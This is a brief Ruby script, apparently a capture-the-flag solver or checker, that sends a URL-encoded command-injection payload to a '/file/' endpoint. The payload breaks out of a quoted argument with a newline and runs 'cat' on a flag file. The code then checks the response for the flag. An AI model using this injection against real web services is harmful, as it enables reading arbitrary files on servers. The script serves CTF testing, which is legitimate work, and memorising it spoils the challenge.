# encoding: ASCII-8bit

require 'socket'
require 'timeout'
require 'httparty'
require_relative './libronsolve'

FLAG_FILE = '/home/ctf/flag.txt'

base_url = get_url()

response = HTTParty.get("#{ base_url }/file/test%22%0acat%20/home/ctf/flag.txt%0aecho%20%22")

check_flag(response.parsed_response, terminate: true)
